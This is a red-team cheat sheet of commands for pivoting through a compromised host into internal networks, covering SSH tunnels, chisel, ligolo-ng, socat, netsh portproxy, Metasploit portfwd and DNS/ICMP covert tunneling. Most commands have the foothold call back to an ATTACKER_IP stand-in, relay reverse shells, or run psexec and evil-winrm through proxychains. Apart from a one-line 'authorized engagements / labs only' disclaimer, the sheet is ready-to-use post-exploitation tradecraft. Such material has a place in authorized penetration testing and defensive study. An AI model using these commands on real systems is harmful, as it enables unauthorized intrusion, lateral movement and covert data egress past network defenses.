# Tunneling & Pivoting

Moving traffic through a foothold to reach internal networks you otherwise
can't touch. Authorized engagements / labs only.

Placeholders: `ATTACKER_IP`, `PIVOT_IP` (compromised host), `TARGET_IP`
(internal), `PORT`.

---

## 0. Concepts

- **Local forward**: open a port on *your* box → reaches a service through the pivot.
- **Remote forward**: open a port on the *pivot* → reaches back to your box.
- **Dynamic / SOCKS**: a SOCKS proxy on your box; tools reach the whole internal
  subnet via proxychains. This is what you usually want for broad access.

---

## 1. SSH tunnels (when you have SSH creds/key to the pivot)

```bash
# Dynamic SOCKS proxy (best general-purpose pivot)
ssh -D 1080 -N -f USER@PIVOT_IP            # SOCKS5 on 127.0.0.1:1080
# Then set /etc/proxychains4.conf:  socks5 127.0.0.1 1080

# Local port forward:  your :8080 -> internal TARGET:80 via pivot
ssh -L 8080:TARGET_IP:80 -N USER@PIVOT_IP

# Remote port forward:  pivot :9001 -> your :9001 (pull a shell/service back)
ssh -R 9001:127.0.0.1:9001 -N USER@PIVOT_IP

# Reverse SOCKS from a pivot you SSH *out* from (pivot has no inbound SSH)
ssh -R 1080 USER@ATTACKER_IP               # SOCKS on attacker side (OpenSSH 7.6+)

# Keepalive / robustness flags
ssh -o ServerAliveInterval=60 -o ExitOnForwardFailure=yes ...
```

Jump through multiple hops:
```bash
ssh -J user@HOST1,user@HOST2 user@HOST3
ssh -L 8080:TARGET:80 -J user@PIVOT1 user@PIVOT2
```

## 2. chisel (HTTP tunnel; great when only web ports egress)

```bash
# --- Reverse SOCKS (most common): server on attacker, client on pivot ---
attacker$ ./chisel server -p 8000 --reverse
pivot$    ./chisel client ATTACKER_IP:8000 R:socks
# -> SOCKS5 on attacker 127.0.0.1:1080 ; use proxychains.

# --- Remote port forward: expose internal TARGET:3389 on attacker:3389 ---
attacker$ ./chisel server -p 8000 --reverse
pivot$    ./chisel client ATTACKER_IP:8000 R:3389:TARGET_IP:3389

# --- Forward SOCKS: server on pivot, client on attacker ---
pivot$    ./chisel server -p 8000 --socks5
attacker$ ./chisel client PIVOT_IP:8000 1080:socks

# Tips: add  --auth user:pass ; run over 443; windows binary chisel.exe same syntax.
```

## 3. ligolo-ng (tun-based; routes a whole subnet, no proxychains)

```bash
# Attacker: create interface + start proxy
attacker$ sudo ip tuntap add user $(whoami) mode tun ligolo
attacker$ sudo ip link set ligolo up
attacker$ ./proxy -selfcert -laddr 0.0.0.0:11601

# Pivot: connect the agent back
pivot$    ./agent -connect ATTACKER_IP:11601 -ignore-cert

# In the ligolo session:
ligolo> session        # select the agent
ligolo> ifconfig       # see the pivot's networks
# Attacker: route the internal subnet through the tun
attacker$ sudo ip route add 10.10.20.0/24 dev ligolo
ligolo> start
# Now connect directly:  nmap 10.10.20.0/24 , no proxychains needed.

# Expose a listener on the pivot back to you (e.g. catch a reverse shell internally)
ligolo> listener_add --addr 0.0.0.0:443 --to 127.0.0.1:443 --tcp
```

## 4. socat

```bash
# Simple TCP relay on a pivot: pivot:PORT -> TARGET:PORT
socat TCP-LISTEN:PORT,fork,reuseaddr TCP:TARGET_IP:PORT

# Encrypted relay / shell handler
socat OPENSSL-LISTEN:443,cert=cert.pem,verify=0,fork TCP:127.0.0.1:22
# Port forward a reverse shell through a pivot back to attacker
pivot$  socat TCP-LISTEN:4444,fork TCP:ATTACKER_IP:4444
```

## 5. proxychains usage (drives SOCKS from chisel/ssh)

```bash
# /etc/proxychains4.conf  (prefer proxychains4 / proxychains-ng)
#   [ProxyList]
#   socks5 127.0.0.1 1080
proxychains4 -q nmap -sT -Pn -n -p 22,80,445,3389 TARGET_IP
proxychains4 -q impacket-psexec DOMAIN/USER@TARGET_IP
proxychains4 -q evil-winrm -i TARGET_IP -u USER -p PASS
proxychains4 -q xfreerdp /v:TARGET_IP /u:USER /p:PASS
# Notes: SOCKS = TCP only, no ICMP → use -Pn -sT with nmap; full connect scans only.
```

## 6. Windows-native pivoting (no extra binaries)

```
# netsh portproxy: forward WINPIVOT:PORT -> internal TARGET:PORT
netsh interface portproxy add v4tov4 listenport=PORT listenaddress=0.0.0.0 ^
      connectport=PORT connectaddress=TARGET_IP
netsh interface portproxy show all
netsh interface portproxy delete v4tov4 listenport=PORT listenaddress=0.0.0.0
# Open the firewall for the listener if needed:
netsh advfirewall firewall add rule name=pp dir=in action=allow protocol=TCP localport=PORT

# plink (PuTTY) dynamic SOCKS / forwards from a Windows pivot
plink.exe -ssh -D 1080 USER@ATTACKER_IP
plink.exe -ssh -R 3389:127.0.0.1:3389 USER@ATTACKER_IP -pw PASS
```

## 7. Metasploit pivoting (if you're in MSF)

```
meterpreter> run autoroute -s 10.10.20.0/24
msf> use auxiliary/server/socks_proxy       # SOCKS for external tools
meterpreter> portfwd add -l 3389 -p 3389 -r TARGET_IP
meterpreter> portfwd add -R -l 4444 -p 4444 -L ATTACKER_IP   # reverse
```

## 8. sshuttle (VPN-like over SSH, no config on target)

```bash
sshuttle -r USER@PIVOT_IP 10.10.20.0/24 --dns
```

## 9. DNS / ICMP tunneling (egress is locked to DNS/ICMP only)

```bash
# dnscat2 — C2/tunnel over DNS (needs a domain NS delegated to your server)
attacker$ ruby dnscat2.rb tunnel.example.com
victim$   ./dnscat tunnel.example.com
# iodine — IP-over-DNS; ptunnel — IP-over-ICMP. Slow; last-resort covert egress.
```

## 10. Reaching internal web apps quickly

```bash
# Once SOCKS is up, point a browser via FoxyProxy at 127.0.0.1:1080, or:
proxychains4 curl -s http://TARGET_IP/
# Local forward a single internal web app to your browser without SOCKS:
ssh -L 8080:INTERNAL_WEB:80 -N USER@PIVOT_IP   # then http://127.0.0.1:8080
```

---
### Quick picker
- Have SSH on the pivot → **ssh -D** (SOCKS) or **sshuttle**.
- Only HTTP(S) egress, Linux or Windows pivot → **chisel reverse**.
- Need to nmap/scan a whole subnet naturally → **ligolo-ng**.
- Windows box, no uploads allowed → **netsh portproxy** / **plink**.

---

## 11. More pivots

### Double pivot with ligolo-ng
```bash
# second agent, bound on the first pivot, reached over the first tunnel:
pivot1$ ./agent -connect ATTACKER_IP:11601 -ignore-cert
# add a second listener/route per subnet in the ligolo console (ifconfig -> ip route add ...)
ligolo> listener_add --addr 0.0.0.0:11601 --to 0.0.0.0:11601 --tcp   # relay for pivot2
```

### gost (flexible, cross-platform)
```bash
attacker$ gost -L socks5://:1080                   # local SOCKS
pivot$    gost -L rtcp://:2222/TARGET:22 -F ATTACKER_IP:PORT   # reverse TCP fwd
pivot$    gost -L socks5://:1080 -F forward         # chainable
```

### Windows native SSH & SOCKS (modern builds ship OpenSSH)
```
ssh -D 1080 -N USER@ATTACKER_IP           # from the Windows pivot
# PowerShell Invoke-SocksProxy (in-memory SOCKS on the pivot)
Import-Module .\Invoke-SocksProxy.ps1; Invoke-SocksProxy -bindPort 1080
```

### rpivot / pivotnacci (SOCKS over HTTP through a web shell)
```bash
attacker$ python server.py --server-port 9999 --proxy-port 1080
pivot$    python client.py --server-ip ATTACKER_IP --server-port 9999
```
